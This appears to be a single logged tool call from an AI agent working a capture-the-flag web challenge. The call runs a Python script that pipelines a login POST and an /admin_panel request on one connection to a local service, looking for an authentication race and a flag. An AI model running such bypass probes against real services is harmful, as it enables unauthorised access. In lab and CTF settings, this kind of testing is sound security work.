# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"HTTP pipelining TOCTOU: 同一 TCP 连接上依次发 POST /login 和 GET /admin_panel","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, re\n\ndef recv_all(s, wait=3.0):\n    s.settimeout(wait)\n    data = b\"\"\n    try:\n        while True:\n            d = s.recv(65536)\n            if not d: break\n            data += d\n    except socket.timeout: pass\n    return data\n\nbody = \"username=test\u0026password=test\"\nlogin_req = f\"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: {len(body)}\\r\\n\\r\\n{body}\"\nadmin_req = \"GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\n\\r\\n\"\n\n# pipeline both requests on one connection\ns = socket.create_connection((\"127.0.0.1\",32881), timeout=10)\ns.sendall((login_req + admin_req).encode())\nd = recv_all(s)\ns.close()\ntxt = d.decode(\"utf-8\",\"replace\")\nprint(\"=== pipelined response ===\")\nprint(\"has 302:\", \"302\" in txt, \"errorModal:\", \"errorModal\" in txt, \"flag:\", \"flag{\" in txt.lower())\n# count responses\nstatuses = re.findall(r\"HTTP/1\\.[01] (\\d+[^\\r\\n]*)\", txt)\nprint(\"statuses:\", statuses)\nm = re.findall(r\"Set-Cookie: session=([^;\\r\\n]+)\", txt)\nprint(\"cookies:\", m)\nEOF"},"identifier":"pipelined_toctou"}
```

